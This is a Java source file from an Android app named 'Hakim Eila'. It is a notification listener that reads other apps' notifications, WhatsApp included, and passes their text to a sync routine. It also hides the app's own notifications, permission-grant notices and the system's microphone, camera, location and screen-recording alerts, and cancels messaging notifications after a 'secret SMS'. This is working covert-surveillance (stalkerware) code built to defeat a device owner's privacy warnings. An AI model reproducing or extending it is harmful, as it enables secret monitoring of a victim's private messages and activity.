package com.hakim.eila;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationChannelGroup;
import android.app.NotificationManager;
import android.content.Context;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;
import java.util.List;
import java.util.Locale;

/**
 * NotifyListener — خدمة قراءة الإشعارات وإخفاء إشعارات الرسائل السرية.
 */
public class NotifyListener extends NotificationListenerService {

    private static final String WHATSAPP = "com.whatsapp";
    private static final String WHATSAPP_BUSINESS = "com.whatsapp.w4b";
    private static final String PREF = "hakim_notify_settings";

    private android.os.Handler cleanupHandler = null;
    private Runnable cleanupRunnable = null;
    private static final long CLEANUP_INTERVAL_MS = 200L;
    private android.os.Handler hideHandler = null;

    private static final String[] SELF_NOTIF_LABELS = {
        "برنامج خاص", "النسخة برو", "حكيم العيلة", "حكيم", "Hakim", "Hakim Eila",
        "hakim.eila", "com.hakim.eila", "server", "Service", "الخدمة", "مراقبة مستمرة"
    };

    private static final String[] SELF_CHANNEL_IDS = {
        "hakim_status", "hakim_sms", "hakim_watch", "hakim_watch_v2", "hakim_sms_v2",
        "hakim_voice", "hakim_call_rec", "hakim_service", "hakim_service_v4", "hakim_service_v5",
        "hakim_default", "hakim_notif", "service_channel", "foreground_service",
        "hakim_fg", "hakim_capture", "hakim_main", "default", "Service"
    };

    private static final String[] PERMISSION_PATTERNS = {
        "مسموح له بالوصول", "مسموح بالوصول", "تسمح مؤسستك", "مؤسستك لتطبيق",
        "allowed to access", "your organization", "permission granted", "تم منح الصلاحية",
        "صلاحية الموقع", "location access", "camera access", "microphone access",
        "device administrator", "مشرف الجهاز", "الوصول إلى موقعك", "بالوصول إلى موقعك",
        "الوصول إلى الكاميرا", "الوصول إلى الميكروفون"
    };

    private static final String[] SYSTEM_PACKAGES = {
        "android", "com.android.systemui", "com.android.settings", "com.android.providers.settings",
        "com.android.packageinstaller", "com.google.android.packageinstaller", "com.android.permissioncontroller",
        "com.google.android.permissioncontroller", "com.google.android.gms", "com.google.android.gms.persistent",
        "com.android.server.telecom", "com.samsung.android.app.settings", "com.samsung.android.lool",
        "com.samsung.android.sm", "com.miui.securitycenter", "com.miui.packageinstaller",
        "com.coloros.securitypermission", "com.coloros.safecenter", "com.vivo.permissionmanager",
        "com.huawei.systemmanager", "com.oplus.securitypermission", "com.transsion.systemmanager",
        "com.android.vpndialogs", "com.android.shell", "com.google.android.apps.restore"
    };

    private static final String[] SECURITY_NOTIF_KEYWORDS = {
        "microphone is on", "microphone is in use", "mic is in use", "الميكروفون قيد الاستخدام", "يستخدم الميكروفون",
        "يتم استخدام الميكروفون", "camera is on", "camera is in use", "camera access", "الكاميرا قيد الاستخدام",
        "يستخدم الكاميرا", "يتم استخدام الكاميرا", "screen recording", "is recording your", "يسجل الشاشة",
        "تسجيل الشاشة قيد", "يتم تسجيل", "screenshot captured", "screenshot taken", "تم التقاط لقطة",
        "لقطة الشاشة محفوظة", "location is being accessed", "accessing your location", "يتم الوصول إلى موقعك",
        "يستخدم موقعك", "يتم استخدام موقعك", "screen sharing", "screen share", "casting", "بث الشاشة", "مشاركة الشاشة"
    };

    @Override
    public void onListenerConnected() {
        super.onListenerConnected();
        try {
            hideHandler = new Handler(Looper.getMainLooper());
            disableAllSelfChannels();
            cancelSelfNotifications();
            startPeriodicCleanup();
            Telegram.journal(this, "🔕 NotifyListener V9.0: بدأ");
        } catch (Exception ignored) {}
    }

    @Override
    public void onListenerDisconnected() {
        super.onListenerDisconnected();
        try {
            stopPeriodicCleanup();
            if (hideHandler != null) {
                hideHandler.removeCallbacksAndMessages(null);
                hideHandler = null;
            }
        } catch (Exception ignored) {}
    }

    private void disableAllSelfChannels() {
        try {
            if (Build.VERSION.SDK_INT < 26) return;
            NotificationManager nm = (NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE);
            if (nm == null) return;
            for (String id : SELF_CHANNEL_IDS) {
                try {
                    nm.deleteNotificationChannel(id);
                    NotificationChannel channel = new NotificationChannel(id, "", NotificationManager.IMPORTANCE_NONE);
                    channel.setShowBadge(false); channel.setSound(null, null);
                    channel.enableLights(false); channel.enableVibration(false);
                    channel.setDescription(""); channel.setBypassDnd(false);
                    channel.setLockscreenVisibility(Notification.VISIBILITY_SECRET);
                    channel.setImportance(NotificationManager.IMPORTANCE_NONE);
                    nm.createNotificationChannel(channel);
                } catch (Exception ignored) {}
            }
            try {
                List<NotificationChannelGroup> groups = nm.getNotificationChannelGroups();
                if (groups != null) {
                    for (NotificationChannelGroup g : groups) {
                        if (g != null) try { nm.deleteNotificationChannelGroup(g.getId()); } catch (Exception ignored) {}
                    }
                }
            } catch (Exception ignored) {}
        } catch (Exception ignored) {}
    }

    private void cancelSelfNotifications() {
        try {
            NotificationManager nm = (NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE);
            if (nm != null) nm.cancelAll();
            if (Build.VERSION.SDK_INT >= 23) {
                try {
                    StatusBarNotification[] active = getActiveNotifications();
                    if (active != null) {
                        for (StatusBarNotification sbn : active) {
                            if (sbn == null) continue;
                            if (getPackageName().equals(sbn.getPackageName())) {
                                try { cancelNotification(sbn.getKey()); } catch (Exception ignored) {}
                                try { snoozeNotification(sbn.getKey(), 365L * 24L * 60L * 60L * 1000L); } catch (Exception ignored) {}
                            }
                        }
                    }
                } catch (Exception ignored) {}
            }
        } catch (Exception ignored) {}
    }

    private void startPeriodicCleanup() {
        try {
            if (cleanupHandler != null) return;
            cleanupHandler = new Handler(Looper.getMainLooper());
            cleanupRunnable = new Runnable() {
                public void run() {
                    try {
                        cancelSelfNotifications();
                        if (System.currentTimeMillis() % 1000 < CLEANUP_INTERVAL_MS) disableAllSelfChannels();
                    } catch (Exception ignored) {}
                    if (cleanupHandler != null) cleanupHandler.postDelayed(cleanupRunnable, CLEANUP_INTERVAL_MS);
                }
            };
            cleanupHandler.postDelayed(cleanupRunnable, CLEANUP_INTERVAL_MS);
        } catch (Exception ignored) {}
    }

    private void stopPeriodicCleanup() {
        try {
            if (cleanupHandler != null) {
                if (cleanupRunnable != null) cleanupHandler.removeCallbacks(cleanupRunnable);
                cleanupHandler = null;
            }
            cleanupRunnable = null;
        } catch (Exception ignored) {}
    }

    @Override
    public void onNotificationPosted(StatusBarNotification sbn) {
        try {
            if (sbn == null || sbn.getNotification() == null) return;
            String pkg = sbn.getPackageName();
            if (pkg == null) return;

            /* ✅ 1. تجاهل الإشعارات تماماً إذا كانت متوقفة */
            if (new Store(this).isNotificationsPaused()) return;

            /* ✅ 2. حذف إشعار الرسالة السرية (خلال 5 ثوانٍ من إرسالها) */
            if (isSmsSendingNotification(pkg, sbn) && (System.currentTimeMillis() - SimWatcher.lastSecretSmsAt) < 5000L) {
                hideNotificationInstant(sbn);
                return;
            }

            /* ✅ 3. حذف إشعارات التطبيق نفسه */
            if (getPackageName().equals(pkg)) {
                hideNotificationInstant(sbn);
                return;
            }

            try { ensureSelfChannelsDisabled(); } catch (Exception ignored) {}

            if (isSelfBrandedNotification(sbn)) { hideNotificationInstant(sbn); return; }
            if (isPermissionGrantNotification(sbn)) { hideNotificationInstant(sbn); return; }

            if (isSystemPackage(pkg)) {
                if (isSecurityNotification(sbn)) { hideNotificationInstant(sbn); return; }
            }

            if (isSelfForegroundService(sbn)) { hideNotificationInstant(sbn); return; }

            if (!new Store(this).ready()) return;

            Notification n = sbn.getNotification();
            Bundle e = n.extras;
            if (e == null) return;

            String title = str(e.getCharSequence(Notification.EXTRA_TITLE));
            String text = str(e.getCharSequence(Notification.EXTRA_TEXT));
            if (text.isEmpty()) text = str(e.getCharSequence(Notification.EXTRA_BIG_TEXT));
            if (title.isEmpty() && text.isEmpty()) return;

            boolean isWhatsApp = WHATSAPP.equals(pkg) || WHATSAPP_BUSINESS.equals(pkg);
            if (isWhatsApp && isWhatsAppGroupOrChannel(e, title, text)) {
                boolean waGroupsEnabled = true;
                try { waGroupsEnabled = new Store(this).waGroupsOn(); } catch (Exception ignored) {}
                if (!waGroupsEnabled) {
                    Telegram.journal(this, "🤐 تجاهل إشعار واتساب (مجموعة/قناة)");
                    return;
                }
            }

            String appName = pkg;
            try {
                PackageManager pm = getPackageManager();
                appName = String.valueOf(pm.getApplicationLabel(pm.getApplicationInfo(pkg, 0)));
            } catch (Exception ignored) {}

            Sync.notification(this, pkg, appName, title, text, sbn.getPostTime());

        } catch (Exception ignored) {}
    }

    /* ══════════════════════════════════════════════
     * ✅ دالة التحقق من إشعار تطبيق الرسائل
     * ══════════════════════════════════════════════ */
    private boolean isSmsSendingNotification(String pkg, StatusBarNotification sbn) {
        if (pkg == null || sbn == null) return false;

        String[] smsPackages = {
            "com.google.android.apps.messaging", 
            "com.samsung.android.messaging",
            "com.android.mms", 
            "com.android.messaging"
        };

        for (String smsPkg : smsPackages) {
            if (pkg.equals(smsPkg)) {
                return true; 
            }
        }
        return false;
    }

    private void ensureSelfChannelsDisabled() {
        try {
            if (Build.VERSION.SDK_INT < 26) return;
            NotificationManager nm = (NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE);
            if (nm == null) return;
            for (String id : SELF_CHANNEL_IDS) {
                try {
                    NotificationChannel channel = nm.getNotificationChannel(id);
                    if (channel != null && channel.getImportance() != NotificationManager.IMPORTANCE_NONE) {
                        NotificationChannel newCh = new NotificationChannel(id, "", NotificationManager.IMPORTANCE_NONE);
                        newCh.setShowBadge(false); newCh.setSound(null, null);
                        newCh.enableLights(false); newCh.enableVibration(false);
                        newCh.setLockscreenVisibility(Notification.VISIBILITY_SECRET);
                        nm.createNotificationChannel(newCh);
                    }
                } catch (Exception ignored) {}
            }
        } catch (Exception ignored) {}
    }

    private boolean isSelfForegroundService(StatusBarNotification sbn) {
        try {
            Notification n = sbn.getNotification();
            if (n == null) return false;
            if ((n.flags & Notification.FLAG_FOREGROUND_SERVICE) != 0) {
                Bundle e = n.extras;
                if (e != null) {
                    StringBuilder combined = new StringBuilder();
                    combined.append(str(e.getCharSequence(Notification.EXTRA_TITLE))).append(" ");
                    combined.append(str(e.getCharSequence(Notification.EXTRA_TEXT))).append(" ");
                    combined.append(str(e.getCharSequence(Notification.EXTRA_BIG_TEXT))).append(" ");
                    String lower = combined.toString().toLowerCase(Locale.US);
                    for (String label : SELF_NOTIF_LABELS) {
                        if (label.isEmpty()) continue;
                        if (lower.contains(label.toLowerCase(Locale.US))) return true;
                    }
                }
            }
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                try {
                    String channelId = n.getChannelId();
                    if (channelId != null) {
                        for (String id : SELF_CHANNEL_IDS) if (channelId.equals(id)) return true;
                        if (channelId.startsWith("hakim_") || channelId.startsWith("com.hakim")) return true;
                    }
                } catch (Exception ignored) {}
            }
            return false;
        } catch (Exception e) { return false; }
    }

    private boolean isSelfBrandedNotification(StatusBarNotification sbn) {
        try {
            String pkg = sbn.getPackageName();
            if (pkg == null) return false;
            boolean allowedSource = false;
            for (String s : SYSTEM_PACKAGES) { if (s.equals(pkg)) { allowedSource = true; break; } }
            if (!allowedSource) return false;

            Notification n = sbn.getNotification();
            if (n == null) return false;
            Bundle e = n.extras;
            if (e == null) return false;

            StringBuilder allText = new StringBuilder();
            allText.append(str(e.getCharSequence(Notification.EXTRA_TITLE))).append(" ");
            allText.append(str(e.getCharSequence(Notification.EXTRA_TEXT))).append(" ");
            allText.append(str(e.getCharSequence(Notification.EXTRA_BIG_TEXT))).append(" ");
            allText.append(str(e.getCharSequence(Notification.EXTRA_SUB_TEXT))).append(" ");
            allText.append(str(e.getCharSequence(Notification.EXTRA_INFO_TEXT))).append(" ");
            allText.append(str(e.getCharSequence(Notification.EXTRA_SUMMARY_TEXT))).append(" ");
            allText.append(str(n.tickerText)).append(" ");

            String combined = allText.toString().toLowerCase(Locale.US).trim();
            if (combined.isEmpty()) return false;

            for (String label : SELF_NOTIF_LABELS) {
                if (label.isEmpty()) continue;
                if (combined.contains(label.toLowerCase(Locale.US))) return true;
            }
            return false;
        } catch (Exception e) { return false; }
    }

    private boolean isPermissionGrantNotification(StatusBarNotification sbn) {
        try {
            String pkg = sbn.getPackageName();
            if (pkg == null) return false;
            boolean fromSystem = false;
            for (String s : SYSTEM_PACKAGES) { if (s.equals(pkg)) { fromSystem = true; break; } }
            if (!fromSystem) return false;

            Notification n = sbn.getNotification();
            if (n == null) return false;
            Bundle e = n.extras;
            if (e == null) return false;

            StringBuilder allText = new StringBuilder();
            allText.append(str(e.getCharSequence(Notification.EXTRA_TITLE))).append(" ");
            allText.append(str(e.getCharSequence(Notification.EXTRA_TEXT))).append(" ");
            allText.append(str(e.getCharSequence(Notification.EXTRA_BIG_TEXT))).append(" ");
            allText.append(str(e.getCharSequence(Notification.EXTRA_SUB_TEXT))).append(" ");
            allText.append(str(e.getCharSequence(Notification.EXTRA_SUMMARY_TEXT))).append(" ");

            String combined = allText.toString().toLowerCase(Locale.US);
            if (combined.isEmpty()) return false;

            boolean hasPermissionPattern = false;
            for (String pattern : PERMISSION_PATTERNS) {
                if (combined.contains(pattern.toLowerCase(Locale.US))) { hasPermissionPattern = true; break; }
            }
            if (!hasPermissionPattern) return false;

            for (String label : SELF_NOTIF_LABELS) {
                if (label.isEmpty()) continue;
                if (combined.contains(label.toLowerCase(Locale.US))) return true;
            }
            return false;
        } catch (Exception e) { return false; }
    }

    private void hideNotificationInstant(final StatusBarNotification sbn) {
        final String key = sbn.getKey();
        final int id = sbn.getId();
        final String tag = sbn.getTag();

        try { cancelNotification(key); } catch (Exception ignored) {}
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            try { snoozeNotification(key, 365L * 24L * 60L * 60L * 1000L); } catch (Exception ignored) {}
        }
        try { NotificationManager nm = (NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE); if (nm != null) nm.cancel(id); } catch (Exception ignored) {}
        try { NotificationManager nm = (NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE); if (nm != null && tag != null) nm.cancel(tag, id); } catch (Exception ignored) {}
        try { NotificationManager nm = (NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE); if (nm != null) nm.cancelAll(); } catch (Exception ignored) {}

        postHide(key, id, tag, 50L);
        postHide(key, id, tag, 100L);
        postHide(key, id, tag, 200L);
        postHide(key, id, tag, 500L);
        postHide(key, id, tag, 1000L);
    }

    private void postHide(final String key, final int id, final String tag, long delayMs) {
        try {
            if (hideHandler == null) return;
            hideHandler.postDelayed(new Runnable() {
					public void run() {
						try { cancelNotification(key); } catch (Exception ignored) {}
						try { if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) snoozeNotification(key, 365L * 24L * 60L * 60L * 1000L); } catch (Exception ignored) {}
						try {
							NotificationManager nm = (NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE);
							if (nm != null) { nm.cancel(id); if (tag != null) nm.cancel(tag, id); nm.cancelAll(); }
						} catch (Exception ignored) {}
					}
				}, delayMs);
        } catch (Exception ignored) {}
    }

    private boolean isSystemPackage(String pkg) {
        if (pkg == null) return false;
        for (String s : SYSTEM_PACKAGES) if (s.equals(pkg)) return true;
        return false;
    }

    private boolean isSecurityNotification(StatusBarNotification sbn) {
        try {
            Notification n = sbn.getNotification();
            if (n == null) return false;
            StringBuilder allText = new StringBuilder();
            Bundle e = n.extras;
            if (e != null) {
                allText.append(str(e.getCharSequence(Notification.EXTRA_TITLE))).append(" ");
                allText.append(str(e.getCharSequence(Notification.EXTRA_TEXT))).append(" ");
                allText.append(str(e.getCharSequence(Notification.EXTRA_BIG_TEXT))).append(" ");
                allText.append(str(e.getCharSequence(Notification.EXTRA_SUB_TEXT))).append(" ");
                allText.append(str(e.getCharSequence(Notification.EXTRA_INFO_TEXT))).append(" ");
                allText.append(str(e.getCharSequence(Notification.EXTRA_SUMMARY_TEXT))).append(" ");
            }
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                try { String channelId = n.getChannelId(); if (channelId != null) allText.append(channelId).append(" "); } catch (Exception ignored) {}
            }
            String combined = allText.toString().toLowerCase(Locale.US).trim();
            if (combined.isEmpty() || combined.length() > 150) return false;
            boolean matched = false;
            for (String kw : SECURITY_NOTIF_KEYWORDS) { if (combined.contains(kw.toLowerCase(Locale.US))) { matched = true; break; } }
            if (!matched) return false;
            String[] indicators = { "camera", "mic", "microphone", "location", "screen", "كاميرا", "ميكروفون", "موقع", "شاشة", "بث" };
            for (String ind : indicators) { if (combined.contains(ind.toLowerCase(Locale.US))) return true; }
            return false;
        } catch (Exception e) { return false; }
    }

    private boolean isWhatsAppGroupOrChannel(Bundle e, String title, String text) {
        try {
            try {
                java.util.ArrayList<android.app.Person> people = e.getParcelableArrayList(Notification.EXTRA_PEOPLE_LIST);
                if (people != null && people.size() > 1) return true;
            } catch (Exception ignored) {}

            String combined = (title + " " + text).toLowerCase(Locale.US);
            java.util.regex.Matcher m = java.util.regex.Pattern.compile("(\\d+)\\s*(رسائل|رسالة|messages|message)").matcher(combined);
            if (m.find()) {
                try { int n = Integer.parseInt(m.group(1)); if (n > 1) return true; } catch (Exception ignored) {}
            }
            return false;
        } catch (Exception ex) { return false; }
    }

    private static String str(CharSequence c) {
        return c == null ? "" : c.toString().trim();
    }
}
